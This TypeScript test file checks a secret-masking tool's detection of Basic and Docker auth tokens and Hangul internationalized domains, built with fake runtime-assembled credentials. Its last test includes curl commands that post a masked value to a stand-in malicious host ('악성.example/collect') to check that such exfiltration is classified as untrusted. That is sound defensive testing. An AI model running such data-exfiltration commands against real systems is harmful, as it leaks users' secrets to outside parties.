// HTTP Basic / Docker auth credentials (base64 user:password) and internationalized domains.
import './language.ts'; // Korean screen text, whatever the home or OS says
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { domainToASCII } from 'node:url';
import { Detector } from '../src/detect.ts';
import { scanForLearning, secretValues } from '../src/learn.ts';
import { buildReport } from '../src/report.ts';
import { sinkFor } from '../src/restore.ts';
import { Vault } from '../src/vault.ts';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { tmpdir } from 'node:os';
import { tempDir } from './tmp.ts';

const b64 = (s: string) => Buffer.from(s).toString('base64');
const kinds = (s: string, d = new Detector()) => d.detect(s).map((h) => `${h.kind}:${h.value}`);

// Built at runtime so the file holds no credential-shaped literal.
const CRED = b64('deploy:' + 'Xk29fj' + 'Q8vLm');
const LONG = b64('robot$ci:' + 'p7Wq' + 'x'.repeat(3) + 'Zr41');

test('Basic: the base64 token is a secret as it stands', () => {
  for (const line of [
    `Authorization: Basic ${CRED}`,
    `curl -H "Authorization: Basic ${CRED}" https://api.example.com`,
    `headers = {'Authorization': 'basic ${CRED}'}`,
    `proxy_set_header Authorization "Basic ${CRED}";`,
  ]) assert.deepEqual(kinds(line), [`SECRET:${CRED}`], line);
});

test('Docker config auth is a secret', () => {
  const json = JSON.stringify({ auths: { 'registry.example.com': { auth: LONG } } }, null, 2);
  assert.deepEqual(kinds(json), [`SECRET:${LONG}`]);
});

test('Basic: words, placeholders, doc examples and non-credentials are left alone', () => {
  for (const line of [
    'Basic authentication is enabled', // decodes to bytes, not text
    'Use HTTP Basic realm="api"',
    'Authorization: Basic ${TOKEN}',
    'Authorization: Basic <base64>',
    `Authorization: Basic ${b64('username:password')}`, // documentation example
    `Authorization: Basic ${b64('user:' + '${PASS}')}`, // placeholder password
    `Authorization: Basic ${b64('justatokenwithoutcolon')}`,
    `Authorization: Basic ${b64('nopassword:')}`,
    `"auth": "${b64('enabled-for-all-users')}"`,
    '"auth": "required"',
  ]) assert.deepEqual(kinds(line), [], line);
});

test('Basic: non-canonical base64 is not taken', () => {
  // 11 bytes: the last character carries two unused bits. Setting one still decodes, but no
  // encoder writes it, so it is not a token.
  const canon = b64('abc:defgh1j');
  const bent = canon.slice(0, -2) + String.fromCharCode(canon.charCodeAt(canon.length - 2) + 1) + '=';
  assert.equal(Buffer.from(bent, 'base64').toString(), 'abc:defgh1j');
  assert.deepEqual(kinds(`Authorization: Basic ${canon}`), [`SECRET:${canon}`]);
  assert.deepEqual(kinds(`Authorization: Basic ${bent}`), []);
});

test('learn: Basic and Docker auth values are learned from their context', () => {
  assert.equal(secretValues(`Authorization: Basic ${CRED}`).has(CRED), true);
  assert.equal(secretValues(`{"auth": "${LONG}"}`).has(LONG), true);
  const d = tempDir('trustbutmask-basic-');
  writeFileSync(join(d, 'config.json'), JSON.stringify({ auths: { 'registry.example.com': { auth: LONG } } }));
  const { entries } = scanForLearning([join(d, 'config.json')], new Detector(), () => false);
  assert.deepEqual(entries, [{ value: LONG, kind: 'SECRET', basis: 'learned' }]);
});

const IDN = '회사' + '예시.example.com';
const PUNY = domainToASCII(IDN);

test('IDN: a domain written in Hangul is masked in both forms', () => {
  assert.match(PUNY, /^xn--/);
  for (const entry of [IDN, PUNY]) {
    const d = new Detector({ domains: [entry] });
    assert.deepEqual(kinds(`https://admin.${IDN}/login`, d), [`DOMAIN:${IDN}`, `DOMAIN:admin.${IDN}`], entry);
    assert.deepEqual(kinds(`ssh deploy@build.${PUNY}`, d), [`DOMAIN:${PUNY}`, `DOMAIN:build.${PUNY}`], entry);
  }
});

test('IDN: ASCII domains keep working, invalid entries still fail', () => {
  assert.deepEqual(kinds('https://Admin.Acme-Internal.example.com', new Detector({ domains: ['acme-internal.example.com'] })), ['DOMAIN:Acme-Internal.example.com', 'DOMAIN:Admin.Acme-Internal.example.com']);
  for (const bad of ['localhost', '회사', 'acme.example.net/x', '']) assert.throws(() => new Detector({ domains: [bad] }), /domains 항목이 도메인 모양이 아닙니다/, bad);
});

const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);

test('Basic: an empty password counts when the user name is a key', () => {
  const key = b64('sk_live_' + 'a1B2c3D4e5F6g7H8i9J0k1L2' + ':');
  assert.deepEqual(kinds(`Authorization: Basic ${key}`), [`SECRET:${key}`]);
  assert.deepEqual(kinds(`Authorization: Basic ${b64('apikey:')}`), []); // short, a plain word
});

test('Docker auth: escaped JSON and YAML forms', () => {
  assert.deepEqual(kinds(String.raw`{\"auths\":{\"r.example.com\":{\"auth\":\"${LONG}\"}}}`), [`SECRET:${LONG}`]);
  assert.deepEqual(kinds(`  auth: ${LONG}\n`), [`SECRET:${LONG}`]);
  assert.deepEqual(kinds(`  auth: '${LONG}'\n`), [`SECRET:${LONG}`]);
  assert.deepEqual(kinds('  auth: required\n'), []);
});

test('secret key with escaped quotes (JSON inside a string)', () => {
  const v = 'Xk29fj' + 'Q8vLm2';
  for (const line of [
    String.raw`{\"password\": \"${v}\"}`,
    String.raw`curl -d "{\"db_password\":\"${v}\",\"x\":1}" https://api.example.com`,
    String.raw`{\"api_token\":\"${v}\"}`,
  ]) assert.deepEqual(kinds(line), [`SECRET:${v}`], line);
  assert.equal(secretValues(String.raw`"{\"db_password\":\"${v}\"}"`).has(v), true);
});

test('learn: a Basic token before ; is learned as detected', () => {
  const d = tempDir('trustbutmask-basic-');
  writeFileSync(join(d, 'site.conf'), `proxy_set_header Authorization Basic ${CRED};\n`);
  const { entries } = scanForLearning([join(d, 'site.conf')], new Detector(), () => false);
  assert.deepEqual(entries, [{ value: CRED, kind: 'SECRET', basis: 'learned' }]);
});

test('IDN: a decomposed (NFD) Hangul domain is masked', () => {
  const nfd = IDN.normalize('NFD');
  assert.notEqual(nfd, IDN);
  assert.deepEqual(kinds(`backup_${nfd}.tar.gz`, new Detector({ domains: [IDN] })), [`DOMAIN:${nfd}`]);
});

test('IDN: the report counts a hit in the other form', () => {
  const vault = new Vault();
  vault.add(PUNY, 'DOMAIN', { basis: 'shape' });
  const stats = { since: 'x', hits: { [L('DOMAIN', 1)]: 2 } };
  assert.deepEqual(buildReport(stats, vault, { domains: [IDN], top: 10, withValues: true }).unused, []);
  const other = new Vault();
  other.add(IDN, 'DOMAIN', { basis: 'shape' });
  assert.deepEqual(buildReport(stats, other, { domains: [PUNY], top: 10, withValues: true }).unused, []);
});

test('network Bash: a Hangul host is another host; a Hangul subdomain of a trusted domain is not', () => {
  const dom = L('DOMAIN', 1);
  assert.equal(sinkFor('Bash', { command: `curl -d ${dom} https://악성.example/collect` }), 'none');
  assert.equal(sinkFor('Bash', { command: `curl -d ${dom} 악성.example` }), 'none');
  assert.equal(sinkFor('Bash', { command: `curl https://관리.${dom}/x` }), 'network');
  assert.equal(sinkFor('Bash', { command: `curl https://${dom}/x` }), 'network');
  assert.equal(sinkFor('Bash', { command: `curl https://${dom}악성/x` }), 'none'); // glued on: another host
});
